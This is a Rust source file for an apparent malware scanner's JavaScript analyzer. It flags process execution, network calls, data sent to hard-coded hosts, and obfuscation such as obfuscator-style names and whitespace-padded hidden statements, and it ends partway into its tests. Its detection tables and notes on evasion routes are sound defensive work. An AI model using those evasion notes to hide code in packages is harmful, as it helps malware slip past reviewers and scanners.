//! JavaScript / TypeScript analyzer.
//!
//! Parses a file with oxc and records capability facts: network access, process execution and
//! dynamic code. Two passes: the first learns which local names are bound to which modules
//! (`const cp = require('child_process')`, `import { exec } from 'node:child_process'`), the
//! second records uses of those names and of risky globals.
//!
//! Names are resolved with oxc's semantic analysis, so a binding applies only to uses of that
//! exact declaration: in minified code, `d = require('axios')` in one function says nothing about
//! an unrelated `d` in another. Built-in names (`fetch`, `eval`, ...) count unless that exact
//! declaration holds a module: minifiers never produce those names, so a local `fetch` is a
//! wrapper, and counting it closes an evasion route (`function fetch(u, o) { ... }`).

use std::collections::{BTreeSet, HashMap, HashSet};

use oxc_allocator::Allocator;
use oxc_ast::ast::{
    Argument, ArrayExpressionElement, AssignmentExpression, AssignmentTarget, BindingIdentifier,
    BindingPattern, CallExpression, ComputedMemberExpression, ExportAllDeclaration,
    ExportFromDeclaration, Expression, IdentifierReference, ImportDeclaration,
    ImportDeclarationSpecifier, ImportExpression, ModuleExportName, NewExpression,
    ObjectPropertyKind, Statement, StaticMemberExpression, StringLiteral, TemplateLiteral,
    VariableDeclarator,
};
use oxc_ast_visit::{Visit, walk};
use oxc_parser::Parser;
use oxc_semantic::{Scoping, SemanticBuilder, SymbolId};
use oxc_span::{GetSpan, SourceType, Span};

use crate::model::{Capability, Fact};

/// Result of analyzing one file.
#[derive(Debug, Clone, Default)]
pub struct JsAnalysis {
    pub facts: Vec<Fact>,
    /// Literal module specifiers this file loads (`require('x')`, `import 'x'`).
    pub imports: BTreeSet<String>,
    /// Modules loaded only when a function runs, not when the file loads (Python
    /// `import` inside a function): importing this file doesn't run them.
    pub deferred_imports: BTreeSet<String>,
    /// False if the parser could not produce an AST; facts are then empty.
    pub parsed: bool,
}

/// Whether turncoat analyzes this path as JavaScript/TypeScript.
pub fn is_js_path(path: &str) -> bool {
    if path.ends_with(".d.ts") || path.ends_with(".d.mts") || path.ends_with(".d.cts") {
        return false;
    }
    [".js", ".cjs", ".mjs", ".ts", ".cts", ".mts", ".jsx", ".tsx"]
        .iter()
        .any(|ext| path.ends_with(ext))
}

pub fn analyze(path: &str, source: &str) -> JsAnalysis {
    let mut tried: Vec<SourceType> = vec![first_source_type(path)];
    // Plain `.js` may be CommonJS (top-level `return`) or ESM; try both before giving up.
    if path.ends_with(".js") {
        tried.push(SourceType::cjs());
        tried.push(SourceType::mjs());
    }
    for source_type in tried {
        if let Some(analysis) = analyze_as(source, source_type) {
            return analysis;
        }
    }
    JsAnalysis {
        parsed: false,
        ..JsAnalysis::default()
    }
}

fn first_source_type(path: &str) -> SourceType {
    if path.ends_with(".cjs") {
        SourceType::cjs()
    } else if path.ends_with(".mjs") {
        SourceType::mjs()
    } else if path.ends_with(".js") {
        SourceType::unambiguous()
    } else {
        SourceType::from_path(path).unwrap_or_else(|_| SourceType::unambiguous())
    }
}

fn analyze_as(source: &str, source_type: SourceType) -> Option<JsAnalysis> {
    let allocator = Allocator::default();
    let ret = Parser::new(&allocator, source, source_type).parse();
    if ret.fatal_error {
        return None;
    }
    // Aliases can be declared before the names they copy (`let t; ... t = https`), so bind until
    // nothing changes. Each pass only grows the maps, so this terminates; the cap is a backstop.
    let semantic = SemanticBuilder::new().build(&ret.program).semantic;
    let names = Names {
        scoping: semantic.scoping(),
    };
    let mut binder = Binder::new(names);
    for _ in 0..4 {
        binder.changed = false;
        binder.named_sites.clear();
        binder.visit_program(&ret.program);
        if !binder.changed {
            break;
        }
    }

    let lines = LineIndex::new(source);
    let mut detector = Detector {
        source,
        lines: &lines,
        names,
        modules: &binder.modules,
        named: &binder.named,
        facts: Vec::new(),
        imports: BTreeSet::new(),
    };
    // Named imports of risky functions are facts in their own right (`promisify(exec)` never
    // calls `exec` directly).
    for site in &binder.named_sites {
        if let Some((cap, api)) = classify(&site.module, &site.export) {
            detector.push_binding(cap, api, site.span);
        }
    }
    detector.visit_program(&ret.program);
    let Detector {
        mut facts, imports, ..
    } = detector;
    facts.extend(obfuscation_facts(source, &ret.program, &lines));
    Some(JsAnalysis {
        facts,
        imports,
        deferred_imports: BTreeSet::new(),
        parsed: true,
    })
}

// ---------------------------------------------------------------------------------------------
// Obfuscation
// ---------------------------------------------------------------------------------------------

/// Distinct `_0x1a2b3c`-style names (javascript-obfuscator's default) at or above which a file
/// counts as machine-obfuscated. Minifiers produce short names (`a`, `e`, `t`), never these.
const OBFUSCATOR_NAMES_MIN: usize = 20;
/// Spaces or tabs before a statement, on its own line, that push it out of view.
const PADDING_MIN: usize = 200;

pub const API_OBFUSCATOR_NAMES: &str = "obfuscator-generated names";
pub const API_PADDING: &str = "code pushed out of view by whitespace";

#[derive(Default)]
struct ObfuscationScan {
    hex_names: HashSet<String>,
    first_hex: Option<Span>,
    statement_starts: HashSet<u32>,
}

impl<'a> Visit<'a> for ObfuscationScan {
    fn visit_binding_identifier(&mut self, it: &BindingIdentifier<'a>) {
        let name = it.name.as_str();
        if is_obfuscator_name(name) {
            self.first_hex.get_or_insert(it.span);
            self.hex_names.insert(name.to_string());
        }
    }

    fn visit_statement(&mut self, it: &Statement<'a>) {
        self.statement_starts.insert(it.span().start);
        walk::walk_statement(self, it);
    }
}

fn is_obfuscator_name(name: &str) -> bool {
    name.strip_prefix("_0x").is_some_and(|hex| {
        (4..=8).contains(&hex.len()) && hex.bytes().all(|b| b.is_ascii_hexdigit())
    })
}

fn obfuscation_facts(
    source: &str,
    program: &oxc_ast::ast::Program<'_>,
    lines: &LineIndex,
) -> Vec<Fact> {
    let mut scan = ObfuscationScan::default();
    scan.visit_program(program);
    let mut facts = Vec::new();
    if scan.hex_names.len() >= OBFUSCATOR_NAMES_MIN
        && let Some(span) = scan.first_hex
    {
        let (line, column) = lines.position(span.start);
        facts.push(Fact {
            capability: Capability::CodeObfuscated,
            api: API_OBFUSCATOR_NAMES.into(),
            line,
            column,
            snippet: format!(
                "{} distinct `_0x...` names; {}",
                scan.hex_names.len(),
                lines.line_text(source, line)
            ),
            binding_site: false,
            deferred: false,
        });
    }
    facts.extend(padding_fact(source, &scan.statement_starts, lines));
    facts
}

/// A statement that starts after a long run of spaces, with code before it on the same line:
/// the line looks finished and the rest sits far off to the right. Checking statement starts
/// (from the parser) means whitespace inside strings, templates or comments never counts.
pub(crate) fn padding_fact(
    source: &str,
    statement_starts: &HashSet<u32>,
    lines: &LineIndex,
) -> Option<Fact> {
    let bytes = source.as_bytes();
    let mut run = 0usize;
    let mut code_before = false;
    for (i, &b) in bytes.iter().enumerate() {
        if b == b' ' || b == b'\t' {
            run += 1;
            continue;
        }
        if b == b'\n' || b == b'\r' {
            code_before = false;
            run = 0;
            continue;
        }
        if run >= PADDING_MIN && code_before {
            let offset = i as u32;
            if statement_starts.contains(&offset) {
                let (line, column) = lines.position(offset);
                let end = source[i..].find('\n').map_or(source.len(), |e| i + e);
                return Some(Fact {
                    capability: Capability::CodeObfuscated,
                    api: API_PADDING.into(),
                    line,
                    column,
                    snippet: format!("[{run} spaces] {}", truncate(source[i..end].trim(), 140)),
                    binding_site: false,
                    deferred: false,
                });
            }
        }
        run = 0;
        code_before = true;
    }
    None
}

// ---------------------------------------------------------------------------------------------
// Classification tables
// ---------------------------------------------------------------------------------------------

const EXEC_FNS: &[&str] = &[
    "exec",
    "execSync",
    "execFile",
    "execFileSync",
    "spawn",
    "spawnSync",
    "fork",
];
const VM_FNS: &[&str] = &[
    "runInNewContext",
    "runInThisContext",
    "runInContext",
    "compileFunction",
    "Script",
    "SourceTextModule",
];
/// Third-party HTTP clients: any use is outbound network.
const HTTP_CLIENTS: &[&str] = &[
    "axios",
    "node-fetch",
    "cross-fetch",
    "got",
    "undici",
    "request",
    "superagent",
    "needle",
    "phin",
    "ky",
];
/// What an HTTP client exports that makes requests, or makes a client that does (`create`,
/// `extend`, `defaults`: `const api = axios.create()` is how most code reaches `api.post`).
/// Anything else (`axios.interceptors`, `axios.isCancel`, an `on` of an unrelated object
/// that a minifier happened to name like the client) is not a request.
const CLIENT_REQUEST_FNS: &[&str] = &[
    "default",
    "request",
    "get",
    "post",
    "put",
    "patch",
    "delete",
    "del",
    "head",
    "options",
    "fetch",
    "stream",
    "postForm",
    "putForm",
    "patchForm",
    "create",
    "extend",
    "defaults",
];
const GLOBAL_OBJECTS: &[&str] = &["globalThis", "global", "window", "self"];

/// Map `module.export` to a capability. `export` is `default` for calling the module itself.
fn classify(module: &str, export: &str) -> Option<(Capability, String)> {
    let module = module.strip_prefix("node:").unwrap_or(module);
    let base = module.split('/').next().unwrap_or(module);
    let api = || format!("{module}.{export}");
    let hit = |cap: Capability| Some((cap, api()));
    match base {
        "child_process" if EXEC_FNS.contains(&export) => hit(Capability::ExecProcess),
        "http" | "https" if matches!(export, "request" | "get") => hit(Capability::NetOutbound),
        "http2" | "tls" if export == "connect" => hit(Capability::NetOutbound),
        "net" if matches!(export, "connect" | "createConnection" | "Socket") => {
            hit(Capability::NetOutbound)
        }
        "dgram" if export == "createSocket" => hit(Capability::NetOutbound),
        "dns" if export == "lookup" || export == "Resolver" || export.starts_with("resolve") => {
            hit(Capability::NetOutbound)
        }
        "vm" if VM_FNS.contains(&export) => hit(Capability::CodeDynamic),
        _ if HTTP_CLIENTS.contains(&module) && CLIENT_REQUEST_FNS.contains(&export) => {
            let api = if export == "default" {
                format!("{module}()")
            } else {
                api()
            };
            Some((Capability::NetOutbound, api))
        }
        _ => None,
    }
}

/// Modules where computed, non-static property access (`cp[name]`) hides which function runs.
fn sensitive_module_capability(module: &str) -> Option<Capability> {
    let module = module.strip_prefix("node:").unwrap_or(module);
    match module.split('/').next().unwrap_or(module) {
        "child_process" => Some(Capability::ExecProcess),
        "vm" => Some(Capability::CodeDynamic),
        "http" | "https" | "http2" | "net" | "tls" | "dgram" | "dns" => {
            Some(Capability::NetOutbound)
        }
        _ => None,
    }
}

// ---------------------------------------------------------------------------------------------
// Pass 1: bindings
// ---------------------------------------------------------------------------------------------

struct NamedSite {
    module: String,
    export: String,
    span: Span,
}

/// What a name refers to: the declaration semantic analysis resolved it to or, for a name
/// declared nowhere in the file (an implicit global), the name itself.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum Key {
    Symbol(SymbolId),
    Global(String),
}

#[derive(Clone, Copy)]
struct Names<'s> {
    scoping: &'s Scoping,
}

impl Names<'_> {
    fn binding(&self, id: &BindingIdentifier<'_>) -> Key {
        match id.symbol_id.get() {
            Some(symbol) => Key::Symbol(symbol),
            None => Key::Global(id.name.to_string()),
        }
    }

    fn reference(&self, id: &IdentifierReference<'_>) -> Key {
        match id
            .reference_id
            .get()
            .and_then(|r| self.scoping.get_reference(r).symbol_id())
        {
            Some(symbol) => Key::Symbol(symbol),
            None => Key::Global(id.name.to_string()),
        }
    }

    /// The name is not declared anywhere in the file, so it is the real global.
    fn is_global(&self, id: &IdentifierReference<'_>) -> bool {
        matches!(self.reference(id), Key::Global(_))
    }

    /// `window.x`, `globalThis.x`, ... UMD wrappers pass these in as parameters, so the names
    /// count even when declared; `self` only as the real global (`var self = this` is common).
    fn is_global_object(&self, id: &IdentifierReference<'_>) -> bool {
        let name = id.name.as_str();
        GLOBAL_OBJECTS.contains(&name) && (name != "self" || self.is_global(id))
    }
}

/// Name -> every module it may hold.
type ModuleBindings = HashMap<Key, BTreeSet<String>>;

struct Binder<'s> {
    names: Names<'s>,
    /// `const cp = require('child_process')`, `import * as cp`, and aliases such as
    /// `const t = isHttps ? https : http` (which binds `t` to both modules).
    modules: ModuleBindings,
    /// name -> (module, export) (`const { exec } = require(...)`, `import { exec }`).
    named: HashMap<Key, (String, String)>,
    named_sites: Vec<NamedSite>,
    changed: bool,
}

impl<'s> Binder<'s> {
    fn new(names: Names<'s>) -> Self {
        Self {
            names,
            modules: HashMap::new(),
            named: HashMap::new(),
            named_sites: Vec::new(),
            changed: false,
        }
    }

    fn bind_modules(&mut self, local: Key, modules: BTreeSet<String>) {
        if modules.is_empty() {
            return;
        }
        let set = self.modules.entry(local).or_default();
        let before = set.len();
        set.extend(modules);
        if set.len() != before {
            self.changed = true;
        }
    }

    /// Modules an expression may evaluate to: `require('m')`, a bound name, or a
    /// conditional/logical choice between those.
    fn module_set(&self, expr: &Expression<'_>) -> BTreeSet<String> {
        let expr = expr.without_parentheses();
        if let Some(module) = require_literal(expr) {
            return BTreeSet::from([module]);
        }
        match expr {
            Expression::Identifier(id) => self
                .modules
                .get(&self.names.reference(id))
                .cloned()
                .unwrap_or_default(),
            Expression::ConditionalExpression(c) => {
                let mut set = self.module_set(&c.consequent);
                set.extend(self.module_set(&c.alternate));
                set
            }
            Expression::LogicalExpression(l) => {
                let mut set = self.module_set(&l.left);
                set.extend(self.module_set(&l.right));
                set
            }
            _ => BTreeSet::new(),
        }
    }

    fn bind_named(&mut self, local: Key, module: &str, export: &str, span: Span) {
        let value = (module.to_string(), export.to_string());
        if self.named.get(&local) != Some(&value) {
            self.named.insert(local, value);
            self.changed = true;
        }
        self.named_sites.push(NamedSite {
            module: module.to_string(),
            export: export.to_string(),
            span,
        });
    }
}

impl<'a> Visit<'a> for Binder<'_> {
    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        if let Some(init) = &it.init {
            let init = init.without_parentheses();
            if let Some(module) = require_literal(init) {
                match &it.id {
                    BindingPattern::BindingIdentifier(id) => {
                        self.bind_modules(self.names.binding(id), BTreeSet::from([module]));
                    }
                    BindingPattern::ObjectPattern(obj) => {
                        for prop in &obj.properties {
                            let Some(export) = prop.key.name() else {
                                continue;
                            };
                            let Some(export) = export.as_js_str().as_str().map(str::to_string)
                            else {
                                continue;
                            };
                            if let Some(local) = binding_identifier(&prop.value) {
                                let local = self.names.binding(local);
                                self.bind_named(local, &module, &export, prop.span);
                            }
                        }
                    }
                    _ => {}
                }
            } else if let Some(member) = init.get_member_expr() {
                // `const exec = require('child_process').exec`
                if let (Some(module), Some(export), BindingPattern::BindingIdentifier(id)) = (
                    require_literal(member.object()),
                    member.static_property_name(),
                    &it.id,
                ) && let Some(export) = export.as_str()
                {
                    self.bind_named(self.names.binding(id), &module, export, it.span);
                }
            } else if let BindingPattern::BindingIdentifier(id) = &it.id {
                // `const t = isHttps ? https : http`, `const a = b`
                let set = self.module_set(init);
                self.bind_modules(self.names.binding(id), set);
            }
        }
        walk::walk_variable_declarator(self, it);
    }

    fn visit_assignment_expression(&mut self, it: &AssignmentExpression<'a>) {
        // `transport = isHttps ? https : http` (assignment after a bare `let transport;`)
        if let AssignmentTarget::AssignmentTargetIdentifier(id) = &it.left {
            let set = self.module_set(&it.right);
            self.bind_modules(self.names.reference(id), set);
        }
        walk::walk_assignment_expression(self, it);
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        let Some(module) = it.source.value.as_str() else {
            return;
        };
        if let Some(specifiers) = &it.specifiers {
            for spec in specifiers {
                match spec {
                    ImportDeclarationSpecifier::ImportDefaultSpecifier(s) => {
                        self.bind_modules(
                            self.names.binding(&s.local),
                            BTreeSet::from([module.to_string()]),
                        );
                    }
                    ImportDeclarationSpecifier::ImportNamespaceSpecifier(s) => {
                        self.bind_modules(
                            self.names.binding(&s.local),
                            BTreeSet::from([module.to_string()]),
                        );
                    }
                    ImportDeclarationSpecifier::ImportSpecifier(s) => {
                        let export = match &s.imported {
                            ModuleExportName::IdentifierName(n) => n.name.as_str(),
                            ModuleExportName::IdentifierReference(n) => n.name.as_str(),
                            ModuleExportName::StringLiteral(l) => match l.value.as_str() {
                                Some(v) => v,
                                None => continue,
                            },
                        };
                        self.bind_named(self.names.binding(&s.local), module, export, s.span);
                    }
                }
            }
        }
    }
}

fn binding_identifier<'b, 'a>(
    pattern: &'b BindingPattern<'a>,
) -> Option<&'b BindingIdentifier<'a>> {
    match pattern {
        BindingPattern::BindingIdentifier(id) => Some(id),
        BindingPattern::AssignmentPattern(p) => binding_identifier(&p.left),
        _ => None,
    }
}

/// `require('x')` or `` require(`x`) `` with a literal specifier.
fn require_literal(expr: &Expression<'_>) -> Option<String> {
    let Expression::CallExpression(call) = expr.without_parentheses() else {
        return None;
    };
    if !call.is_require_call() {
        return None;
    }
    literal_argument(call.arguments.first()?)
}

fn literal_argument(arg: &Argument<'_>) -> Option<String> {
    match arg {
        Argument::StringLiteral(s) => s.value.as_str().map(str::to_string),
        Argument::TemplateLiteral(t) if t.expressions.is_empty() && t.quasis.len() == 1 => t.quasis
            [0]
        .value
        .cooked
        .and_then(|c| c.as_str())
        .map(str::to_string),
        _ => None,
    }
}

fn literal_expression(expr: &Expression<'_>) -> Option<String> {
    match expr.without_parentheses() {
        Expression::StringLiteral(s) => s.value.as_str().map(str::to_string),
        Expression::TemplateLiteral(t) if t.expressions.is_empty() && t.quasis.len() == 1 => t
            .quasis[0]
            .value
            .cooked
            .and_then(|c| c.as_str())
            .map(str::to_string),
        _ => None,
    }
}

// ---------------------------------------------------------------------------------------------
// Pass 2: detection
// ---------------------------------------------------------------------------------------------

struct Detector<'s> {
    source: &'s str,
    lines: &'s LineIndex,
    names: Names<'s>,
    modules: &'s ModuleBindings,
    named: &'s HashMap<Key, (String, String)>,
    facts: Vec<Fact>,
    imports: BTreeSet<String>,
}

impl Detector<'_> {
    fn push(&mut self, capability: Capability, api: String, span: Span) {
        self.push_fact(capability, api, span, false);
    }

    /// A fact recorded where a risky function is imported rather than used.
    fn push_binding(&mut self, capability: Capability, api: String, span: Span) {
        self.push_fact(capability, api, span, true);
    }

    fn push_fact(&mut self, capability: Capability, api: String, span: Span, binding_site: bool) {
        let (line, column) = self.lines.position(span.start);
        let snippet = self.lines.line_text(self.source, line);
        self.facts.push(Fact {
            capability,
            api,
            line,
            column,
            snippet,
            binding_site,
            deferred: false,
        });
    }

    fn member_access(&mut self, object: &Expression<'_>, property: Option<&str>, span: Span) {
        let modules: BTreeSet<String> = match object.without_parentheses() {
            Expression::Identifier(id) => {
                if self.names.is_global_object(id) {
                    match property {
                        Some("fetch") => self.push(Capability::NetOutbound, "fetch".into(), span),
                        Some("eval") => self.push(Capability::CodeDynamic, "eval".into(), span),
                        Some("Function") => {
                            self.push(Capability::CodeDynamic, "Function".into(), span)
                        }
                        _ => {}
                    }
                    return;
                }
                match self.modules.get(&self.names.reference(id)) {
                    Some(m) => m.clone(),
                    None => return,
                }
            }
            other => match require_literal(other) {
                Some(m) => BTreeSet::from([m]),
                None => return,
            },
        };
        for module in &modules {
            match property {
                Some(prop) => {
                    if let Some((cap, api)) = classify(module, prop) {
                        self.push(cap, api, span);
                    }
                }
                None => {
                    if let Some(cap) = sensitive_module_capability(module) {
                        let module = module.strip_prefix("node:").unwrap_or(module);
                        self.push(cap, format!("{module}[<computed>]"), span);
                    }
                }
            }
        }
    }

    /// The declaration this name resolves to holds a module (`const fetch = require(...)`).
    fn is_module_bound(&self, key: &Key) -> bool {
        self.named.contains_key(key) || self.modules.contains_key(key)
    }

    /// Is `callee` a function that makes a network request? `fetch`, `navigator.sendBeacon`,
    /// and anything [`classify`] maps to outbound network (`https.request`, `axios.post`, a
    /// default-imported HTTP client, including transpiled `(0, x.default)(...)` calls).
    fn is_network_callee(&self, callee: &Expression<'_>) -> bool {
        let outbound = |module: &str, export: &str| {
            classify(module, export).is_some_and(|(cap, _)| cap == Capability::NetOutbound)
        };
        match callee.without_parentheses() {
            Expression::Identifier(id) => {
                let key = self.names.reference(id);
                (id.name == "fetch" && !self.is_module_bound(&key))
                    || self.named.get(&key).is_some_and(|(m, e)| outbound(m, e))
                    || self
                        .modules
                        .get(&key)
                        .is_some_and(|ms| ms.iter().any(|m| outbound(m, "default")))
            }
            Expression::StaticMemberExpression(m) => {
                let prop = m.property.name.as_str();
                match m.object.without_parentheses() {
                    Expression::Identifier(o) if self.names.is_global_object(o) => prop == "fetch",
                    Expression::Identifier(o)
                        if o.name == "navigator" && self.names.is_global(o) =>
                    {
                        prop == "sendBeacon"
                    }
                    Expression::Identifier(o) => self
                        .modules
                        .get(&self.names.reference(o))
                        .is_some_and(|ms| ms.iter().any(|m| outbound(m, prop))),
                    other => require_literal(other).is_some_and(|m| outbound(&m, prop)),
                }
            }
            Expression::SequenceExpression(seq) => seq
                .expressions
                .last()
                .is_some_and(|last| self.is_network_callee(last)),
            _ => false,
        }
    }

    /// `fetch('https://host/path', { headers: { k: secret } })`: a network request to a host
    /// written into the code, carrying data from the program, either as an argument that isn't
    /// a literal or a callback, or as an expression inside the URL. Returns the host.
    fn data_sent_to_literal_host(&self, call: &CallExpression<'_>) -> Option<String> {
        if !self.is_network_callee(&call.callee) {
            return None;
        }
        let (url, url_has_data) = match call.arguments.first()? {
            Argument::StringLiteral(s) => (s.value.as_str()?.to_string(), false),
            Argument::TemplateLiteral(t) => (
                t.quasis.first()?.value.cooked?.as_str()?.to_string(),
                !t.expressions.is_empty(),
            ),
            _ => return None,
        };
        let lower = url.trim_start().to_ascii_lowercase();
        if !SCHEMES.iter().any(|s| lower.starts_with(s)) {
            return None;
        }
        let host = extract_hosts(&lower).into_iter().next()?;
        let sends = url_has_data
            || call
                .arguments
                .iter()
                .skip(1)
                .any(|a| a.as_expression().is_some_and(carries_data));
        sends.then_some(host)
    }

    fn hosts(&mut self, text: &str, span: Span) {
        for host in extract_hosts(text) {
            self.push(Capability::NetHost, host, span);
        }
    }
}

impl<'a> Visit<'a> for Detector<'_> {
    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        self.member_access(&it.object, Some(it.property.name.as_str()), it.span);
        walk::walk_static_member_expression(self, it);
    }

    fn visit_computed_member_expression(&mut self, it: &ComputedMemberExpression<'a>) {
        let prop = it
            .static_property_name()
            .and_then(|p| p.as_str())
            .map(str::to_string);
        self.member_access(&it.object, prop.as_deref(), it.span);
        walk::walk_computed_member_expression(self, it);
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        if let Some(host) = self.data_sent_to_literal_host(it) {
            self.push(Capability::NetSend, host, it.span);
        }
        if let Expression::Identifier(id) = it.callee.without_parentheses() {
            let key = self.names.reference(id);
            let builtin = !self.is_module_bound(&key);
            match id.name.as_str() {
                "eval" if builtin => self.push(Capability::CodeDynamic, "eval".into(), it.span),
                "Function" if builtin => {
                    self.push(Capability::CodeDynamic, "Function".into(), it.span)
                }
                "fetch" if builtin => self.push(Capability::NetOutbound, "fetch".into(), it.span),
                // By name even when declared: CommonJS wrappers pass `require` in as a parameter.
                "require" => match it.arguments.first().and_then(literal_argument) {
                    Some(module) => {
                        self.imports.insert(module);
                    }
                    None if !it.arguments.is_empty() => self.push(
                        Capability::CodeDynamic,
                        "require(<non-literal>)".into(),
                        it.span,
                    ),
                    None => {}
                },
                _ => {
                    if let Some((module, export)) = self.named.get(&key).cloned() {
                        if let Some((cap, api)) = classify(&module, &export) {
                            self.push(cap, api, it.span);
                        }
                    } else if let Some(modules) = self.modules.get(&key).cloned() {
                        for module in &modules {
                            if let Some((cap, api)) = classify(module, "default") {
                                self.push(cap, api, it.span);
                            }
                        }
                    }
                }
            }
        }
        walk::walk_call_expression(self, it);
    }

    fn visit_new_expression(&mut self, it: &NewExpression<'a>) {
        if let Expression::Identifier(id) = it.callee.without_parentheses() {
            let name = id.name.as_str();
            let key = self.names.reference(id);
            let builtin = !self.is_module_bound(&key);
            match name {
                "Function" if builtin => {
                    self.push(Capability::CodeDynamic, "Function".into(), it.span)
                }
                "WebSocket" | "XMLHttpRequest" | "EventSource" if builtin => {
                    self.push(Capability::NetOutbound, name.to_string(), it.span)
                }
                _ => {
                    if let Some((module, export)) = self.named.get(&key).cloned()
                        && let Some((cap, api)) = classify(&module, &export)
                    {
                        self.push(cap, api, it.span);
                    }
                }
            }
        }
        walk::walk_new_expression(self, it);
    }

    fn visit_import_expression(&mut self, it: &ImportExpression<'a>) {
        match literal_expression(&it.source) {
            Some(module) => {
                self.imports.insert(module);
            }
            None => self.push(
                Capability::CodeDynamic,
                "import(<non-literal>)".into(),
                it.span,
            ),
        }
        walk::walk_import_expression(self, it);
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        if let Some(module) = it.source.value.as_str() {
            self.imports.insert(module.to_string());
        }
        // Don't walk into the source literal: a module specifier is not a host mention.
    }

    fn visit_export_from_declaration(&mut self, it: &ExportFromDeclaration<'a>) {
        if let Some(module) = it.source.value.as_str() {
            self.imports.insert(module.to_string());
        }
    }

    fn visit_export_all_declaration(&mut self, it: &ExportAllDeclaration<'a>) {
        if let Some(module) = it.source.value.as_str() {
            self.imports.insert(module.to_string());
        }
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        if let Some(text) = it.value.as_str() {
            self.hosts(text, it.span);
        }
    }

    fn visit_template_literal(&mut self, it: &TemplateLiteral<'a>) {
        for quasi in &it.quasis {
            self.hosts(quasi.value.raw.as_str(), quasi.span);
        }
        walk::walk_template_literal(self, it);
    }
}

// ---------------------------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------------------------

/// Does this request argument carry values from the program? Literals don't, and neither do
/// callbacks (`https.get(url, res => ...)`); objects and arrays do if any value inside does.
fn carries_data(expr: &Expression<'_>) -> bool {
    match expr.without_parentheses() {
        Expression::StringLiteral(_)
        | Expression::NumericLiteral(_)
        | Expression::BooleanLiteral(_)
        | Expression::NullLiteral(_)
        | Expression::BigIntLiteral(_)
        | Expression::RegExpLiteral(_)
        | Expression::FunctionExpression(_)
        | Expression::ArrowFunctionExpression(_) => false,
        Expression::Identifier(id) => id.name != "undefined",
        Expression::TemplateLiteral(t) => !t.expressions.is_empty(),
        Expression::ObjectExpression(o) => o.properties.iter().any(|p| match p {
            ObjectPropertyKind::ObjectProperty(p) => carries_data(&p.value),
            ObjectPropertyKind::SpreadProperty(_) => true,
            ObjectPropertyKind::MethodProperty(_) => false,
        }),
        Expression::ArrayExpression(a) => a.elements.iter().any(|e| match e {
            ArrayExpressionElement::SpreadElement(_) => true,
            ArrayExpressionElement::Elision(_) => false,
            other => other.as_expression().is_some_and(carries_data),
        }),
        _ => true,
    }
}

pub(crate) const SCHEMES: &[&str] = &["http://", "https://", "ws://", "wss://", "ftp://"];

/// Hosts of URLs that appear in `text`, lowercased and de-duplicated, in order of appearance.
pub fn extract_hosts(text: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let lower = text.to_ascii_lowercase();
    for scheme in SCHEMES {
        let mut from = 0;
        while let Some(pos) = lower[from..].find(scheme) {
            let start = from + pos + scheme.len();
            let rest = &lower[start..];
            let end = rest
                .find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_')))
                .unwrap_or(rest.len());
            let host = rest[..end].trim_end_matches('.');
            if host.contains('.') || host == "localhost" {
                let host = host.to_string();
                if !out.contains(&host) {
                    out.push(host);
                }
            }
            from = start;
        }
    }
    out
}

pub(crate) struct LineIndex {
    starts: Vec<u32>,
}

impl LineIndex {
    pub(crate) fn new(source: &str) -> Self {
        let mut starts = vec![0u32];
        for (i, b) in source.bytes().enumerate() {
            if b == b'\n' {
                starts.push(i as u32 + 1);
            }
        }
        Self { starts }
    }

    /// 1-based line and column (column counted in bytes).
    pub(crate) fn position(&self, offset: u32) -> (u32, u32) {
        let idx = match self.starts.binary_search(&offset) {
            Ok(i) => i,
            Err(i) => i - 1,
        };
        (idx as u32 + 1, offset - self.starts[idx] + 1)
    }

    pub(crate) fn line_text(&self, source: &str, line: u32) -> String {
        let idx = (line - 1) as usize;
        let start = self.starts[idx] as usize;
        let end = self
            .starts
            .get(idx + 1)
            .map(|&e| e as usize)
            .unwrap_or(source.len());
        let text = source[start..end].trim();
        truncate(text, 160)
    }
}

pub(crate) fn truncate(text: &str, max: usize) -> String {
    if text.len() <= max {
        return text.to_string();
    }
    let mut cut = max;
    while !text.is_char_boundary(cut) {
        cut -= 1;
    }
    format!("{}...", &text[..cut])
}

#[cfg(test)]
mod tests {
    use super::*;

    fn apis(src: &str) -> Vec<String> {
        let mut v: Vec<String> = analyze("index.js", src)
            .facts
            .into_iter()
            .map(|f| format!("{} {}", f.capability, f.api))
            .collect();
        v.sort();
        v.dedup();
        v
    }

    fn obfuscator_style(names: usize) -> String {
        let mut src = String::from("(function(){");
        for i in 0..names {
            src.push_str(&format!("var _0x{:04x}a{i}=1;", 0x1a2b + i));
        }
        src.push_str("})();");
        src
    }

    #[test]
    fn obfuscator_names() {
        assert_eq!(
            apis(&obfuscator_style(25)),
            vec!["code.obfuscated obfuscator-generated names"]
        );
        // A handful of such names, or names that only look similar, are not enough.
        assert!(apis(&obfuscator_style(5)).is_empty());
        assert!(apis("var _0xZZZZ=1,_0x=2,_0x12=3; function _0x1234567890(){}").is_empty());
        // Ordinary minified code.
        assert!(
            apis("!function(e,t){var n=e.a,r=t.b;function o(i){return n+i}e.x=o}(a,b);").is_empty()
        );
    }

    #[test]
    fn code_pushed_out_of_view() {
        let pad = " ".repeat(300);
        let src = format!("module.exports = 1;{pad}global['r']=require;\n");
        let facts = analyze("index.js", &src).facts;
        assert_eq!(facts.len(), 1);
        assert_eq!(facts[0].api, API_PADDING);
        assert_eq!(facts[0].line, 1);
        assert!(
            facts[0]
                .snippet
                .starts_with("[300 spaces] global['r']=require;")
        );
        // Indentation on its own line, whitespace inside strings, templates and comments:
        // nothing is hidden.
        for src in [
            format!("if (a) {{\n{pad}b();\n}}"),
            format!("var s = '{pad}x';"),
            format!("var t = `{pad}x`;"),
            format!("var c = 1; /*{pad}x */"),
            format!("var c = 1; //{pad}x"),
            format!("var c = 1;{}b();", " ".repeat(150)),
        ] {
            assert!(apis(&src).is_empty(), "{src:?}");
        }
    }

    #[test]
    fn require_member_call() {
        let src = "const cp = require('child_process');\ncp.exec('id');";
        assert_eq!(apis(src), vec!["exec.process child_process.exec"]);
    }

    #[test]
